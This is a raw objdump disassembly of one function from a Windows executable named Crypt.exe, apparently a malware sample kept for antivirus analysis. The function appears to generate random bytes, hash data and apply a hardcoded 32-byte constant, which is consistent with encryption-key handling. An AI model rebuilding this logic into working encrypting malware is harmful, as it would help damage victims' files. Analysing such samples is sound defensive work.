
/mnt/data/drweb_staging/artifacts/encrypted/Crypt.exe:     file format pei-i386


Disassembly of section .text:

004053e0 <.text+0x43e0>:
  4053e0:	55                   	push   ebp
  4053e1:	8b ec                	mov    ebp,esp
  4053e3:	83 e4 f0             	and    esp,0xfffffff0
  4053e6:	83 ec 78             	sub    esp,0x78
  4053e9:	a1 54 40 43 00       	mov    eax,ds:0x434054
  4053ee:	33 c4                	xor    eax,esp
  4053f0:	89 44 24 74          	mov    DWORD PTR [esp+0x74],eax
  4053f4:	8b 45 08             	mov    eax,DWORD PTR [ebp+0x8]
  4053f7:	56                   	push   esi
  4053f8:	57                   	push   edi
  4053f9:	68 a0 18 43 00       	push   0x4318a0
  4053fe:	89 54 24 38          	mov    DWORD PTR [esp+0x38],edx
  405402:	8b f9                	mov    edi,ecx
  405404:	89 44 24 3c          	mov    DWORD PTR [esp+0x3c],eax
  405408:	ff 15 24 70 42 00    	call   DWORD PTR ds:0x427024
  40540e:	85 c0                	test   eax,eax
  405410:	74 19                	je     0x40542b
  405412:	68 b0 18 43 00       	push   0x4318b0
  405417:	50                   	push   eax
  405418:	ff 15 1c 70 42 00    	call   DWORD PTR ds:0x42701c
  40541e:	85 c0                	test   eax,eax
  405420:	74 09                	je     0x40542b
  405422:	6a 20                	push   0x20
  405424:	8d 4c 24 40          	lea    ecx,[esp+0x40]
  405428:	51                   	push   ecx
  405429:	ff d0                	call   eax
  40542b:	6a 00                	push   0x0
  40542d:	e8 6a d9 00 00       	call   0x412d9c
  405432:	83 c4 04             	add    esp,0x4
  405435:	50                   	push   eax
  405436:	e8 ac cd 00 00       	call   0x4121e7
  40543b:	83 c4 04             	add    esp,0x4
  40543e:	33 f6                	xor    esi,esi
  405440:	e8 81 cd 00 00       	call   0x4121c6
  405445:	25 ff 00 00 80       	and    eax,0x800000ff
  40544a:	79 07                	jns    0x405453
  40544c:	48                   	dec    eax
  40544d:	0d 00 ff ff ff       	or     eax,0xffffff00
  405452:	40                   	inc    eax
  405453:	88 44 34 3e          	mov    BYTE PTR [esp+esi*1+0x3e],al
  405457:	46                   	inc    esi
  405458:	83 fe 0e             	cmp    esi,0xe
  40545b:	72 e3                	jb     0x405440
  40545d:	83 7f 14 10          	cmp    DWORD PTR [edi+0x14],0x10
  405461:	8b 47 10             	mov    eax,DWORD PTR [edi+0x10]
  405464:	72 02                	jb     0x405468
  405466:	8b 3f                	mov    edi,DWORD PTR [edi]
  405468:	8d 4c 24 4c          	lea    ecx,[esp+0x4c]
  40546c:	51                   	push   ecx
  40546d:	50                   	push   eax
  40546e:	57                   	push   edi
  40546f:	e8 dc 79 00 00       	call   0x40ce50
  405474:	8b 4c 24 40          	mov    ecx,DWORD PTR [esp+0x40]
  405478:	8d 44 24 1c          	lea    eax,[esp+0x1c]
  40547c:	83 c4 0c             	add    esp,0xc
  40547f:	8d 54 24 3c          	lea    edx,[esp+0x3c]
  405483:	0f 57 c0             	xorps  xmm0,xmm0
  405486:	0f 29 44 24 10       	movaps XMMWORD PTR [esp+0x10],xmm0
  40548b:	0f 29 44 24 20       	movaps XMMWORD PTR [esp+0x20],xmm0
  405490:	50                   	push   eax
  405491:	c6 44 24 14 09       	mov    BYTE PTR [esp+0x14],0x9
  405496:	e8 a5 6c 00 00       	call   0x40c140
  40549b:	83 c4 04             	add    esp,0x4
  40549e:	c7 44 24 10 28 b8 e9 	mov    DWORD PTR [esp+0x10],0xfae9b828
  4054a5:	fa 
  4054a6:	8d 44 24 10          	lea    eax,[esp+0x10]
  4054aa:	c7 44 24 14 17 89 a6 	mov    DWORD PTR [esp+0x14],0x7ea68917
  4054b1:	7e 
  4054b2:	8d 54 24 3c          	lea    edx,[esp+0x3c]
  4054b6:	c7 44 24 18 48 bf 47 	mov    DWORD PTR [esp+0x18],0x1947bf48
  4054bd:	19 
  4054be:	8d 4c 24 5c          	lea    ecx,[esp+0x5c]
  4054c2:	c7 44 24 1c 40 da 1a 	mov    DWORD PTR [esp+0x1c],0x651ada40
  4054c9:	65 
  4054ca:	50                   	push   eax
  4054cb:	c7 44 24 24 de 0a 7c 	mov    DWORD PTR [esp+0x24],0xac7c0ade
  4054d2:	ac 
  4054d3:	c7 44 24 28 58 2d e8 	mov    DWORD PTR [esp+0x28],0x94e82d58
  4054da:	94 
  4054db:	c7 44 24 2c 8c 6e 99 	mov    DWORD PTR [esp+0x2c],0xd3996e8c
  4054e2:	d3 
  4054e3:	c7 44 24 30 dd d9 72 	mov    DWORD PTR [esp+0x30],0x4872d9dd
  4054ea:	48 
  4054eb:	e8 50 6c 00 00       	call   0x40c140
  4054f0:	83 c4 04             	add    esp,0x4
  4054f3:	8d 44 24 5c          	lea    eax,[esp+0x5c]
  4054f7:	ff 74 24 38          	push   DWORD PTR [esp+0x38]
  4054fb:	6a 20                	push   0x20
  4054fd:	50                   	push   eax
  4054fe:	e8 1d 70 00 00       	call   0x40c520
  405503:	8b 8c 24 88 00 00 00 	mov    ecx,DWORD PTR [esp+0x88]
  40550a:	83 c4 0c             	add    esp,0xc
  40550d:	5f                   	pop    edi
  40550e:	5e                   	pop    esi
  40550f:	33 cc                	xor    ecx,esp
  405511:	e8 67 8b 00 00       	call   0x40e07d
  405516:	8b e5                	mov    esp,ebp
  405518:	5d                   	pop    ebp
  405519:	c3                   	ret
